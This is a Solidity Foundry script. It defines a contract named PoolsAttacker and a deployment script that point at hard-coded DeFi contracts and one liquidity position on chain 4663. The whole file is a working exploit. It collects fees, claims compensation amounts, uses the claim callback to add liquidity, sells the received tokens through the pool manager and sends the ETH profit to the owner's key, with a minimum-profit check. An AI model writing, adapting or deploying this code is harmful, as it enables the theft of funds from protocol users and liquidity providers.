// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";

struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }

interface IERC20X { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface IWETHX is IERC20X { function deposit() external payable; }
interface ICompX { function claim(uint256,uint256,uint256) external; function amounts(uint256) external view returns (uint128,uint128); function minLiquidityIncrease() external view returns (uint128); }
interface ISplitX { function collectFees(uint256[] calldata) external; function increaseLiquidity(uint256,uint256,uint128,uint128,bytes calldata) external; }
interface IPMX { function ownerOf(uint256) external view returns (address); function getPoolAndPositionInfo(uint256) external view returns (PoolKey memory, uint256); function getPositionLiquidity(uint256) external view returns (uint128); }
interface ISVX { function getSlot0(bytes32) external view returns (uint160,int24,uint24,uint24); }
interface IPoolManagerX {
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function sync(address currency) external;
    function settle() external payable returns (uint256);
    function take(address currency, address to, uint256 amount) external;
}

contract PoolsAttacker {
    address constant SPLIT = 0xeFF166AAf189323c58dc27eD1206EB2C37FaACDf;
    address constant COMP = 0xf9526Dd3361fe0ba6b7a99533ed471D3E808E99a;
    address constant TOKEN = 0x18E674231A58c239Dc7DaeDcffE15Ec3A24cff5c;
    address constant PM = 0x58daec3116aae6D93017bAAea7749052E8a04fA7;
    address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant POOLMGR = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address constant STATEVIEW = 0xF3334192D15450CdD385c8B70e03f9A6bD9E673b;
    uint256 public immutable tokenId;
    uint256 public immutable minProfitWei;
    address public immutable owner;
    uint256 public received0;
    uint256 public received1;

    constructor(uint256 tid, uint256 minProfit, address owner_) {
        tokenId = tid; minProfitWei = minProfit; owner = owner_;
    }
    receive() external payable {}

    function attack() external payable {
        require(msg.sender == owner, "only owner");
        uint256 startValue = address(this).balance;
        uint256[] memory ids = new uint256[](1); ids[0] = tokenId;
        ISplitX(SPLIT).collectFees(ids);
        ICompX(COMP).claim(tokenId, 0, 0);
        _sellAll();
        uint256 endValue = address(this).balance;
        if (minProfitWei > 0) {
            require(endValue >= startValue + minProfitWei, "profit below min");
        }
        (bool ok,) = owner.call{value: endValue}("");
        require(ok, "sweep failed");
    }

    function onClaimed(PoolKey memory, uint256, uint256 c0, uint256 c1) external {
        require(msg.sender == COMP, "only comp");
        received0 = c0; received1 = c1;
        uint256 ethBal = address(this).balance;
        if (ethBal > 0) {
            IWETHX(WETH).deposit{value: ethBal}();
            IWETHX(WETH).transfer(PM, IWETHX(WETH).balanceOf(address(this)));
        }
        uint256 tb = IERC20X(TOKEN).balanceOf(address(this));
        if (tb > 0) IERC20X(TOKEN).transfer(PM, tb);
        ISplitX(SPLIT).increaseLiquidity(tokenId, 1e20, type(uint128).max, type(uint128).max, "");
    }

    function _sellAll() internal {
        uint256 bal = IERC20X(TOKEN).balanceOf(address(this));
        if (bal == 0) return;
        (PoolKey memory key,) = IPMX(PM).getPoolAndPositionInfo(tokenId);
        IPoolManagerX(POOLMGR).unlock(abi.encode(key, bal));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == POOLMGR, "only pm");
        (PoolKey memory key, uint256 amountIn) = abi.decode(data, (PoolKey, uint256));
        bytes32 pid = keccak256(abi.encode(key));
        (uint160 sqrtP,,,) = ISVX(STATEVIEW).getSlot0(pid);
        uint160 limit = uint160(uint256(sqrtP) * 110 / 100);
        int256 delta = IPoolManagerX(POOLMGR).swap(key, SwapParams({zeroForOne: false, amountSpecified: -int256(amountIn), sqrtPriceLimitX96: limit}), "");
        int128 d0 = int128(delta >> 128);
        int128 d1 = int128(delta);
        require(d0 > 0 && d1 < 0, "bad delta");
        uint256 outAmt = uint256(uint128(d0));
        uint256 inAmt = uint256(uint128(-d1));
        require(inAmt <= amountIn, "in too high");
        IPoolManagerX(POOLMGR).sync(TOKEN);
        IERC20X(TOKEN).transfer(POOLMGR, inAmt);
        IPoolManagerX(POOLMGR).settle();
        IPoolManagerX(POOLMGR).take(address(0), address(this), outAmt);
        return abi.encode(outAmt);
    }
}

contract PoolsClaim is Script {
    address constant SPLIT = 0xeFF166AAf189323c58dc27eD1206EB2C37FaACDf;
    address constant COMP = 0xf9526Dd3361fe0ba6b7a99533ed471D3E808E99a;
    address constant PM = 0x58daec3116aae6D93017bAAea7749052E8a04fA7;
    address constant TOKEN = 0x18E674231A58c239Dc7DaeDcffE15Ec3A24cff5c;
    uint256 constant TOKEN_ID = 505052;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        require(block.chainid == 4663, "wrong chain id (want 4663)");
        require(IPMX(PM).ownerOf(TOKEN_ID) == SPLIT, "position not owned by legacyB splitter");
        require(ICompX(COMP).minLiquidityIncrease() == 1e20, "unexpected minLiquidityIncrease");
        (uint128 a0, uint128 a1) = ICompX(COMP).amounts(TOKEN_ID);
        require(a0 > 0 || a1 > 0, "no attributed amounts to claim");
        require(address(IPMX(PM)) != address(0), "pm");
        uint256 capitalWei = vm.envOr("CAPITAL_WEI", uint256(0.03 ether));
        uint256 minProfitWei = vm.envOr("MIN_PROFIT_WEI", uint256(0.0035 ether));
        require(owner.balance >= capitalWei + 0.001 ether, "owner needs capital + gas");
        vm.startBroadcast(pk);
        PoolsAttacker attacker = new PoolsAttacker(TOKEN_ID, minProfitWei, owner);
        attacker.attack{value: capitalWei}();
        vm.stopBroadcast();
        require(IPMX(PM).getPositionLiquidity(TOKEN_ID) >= 83574188046840591947412 + 1e20, "liquidity floor not added");
    }
}
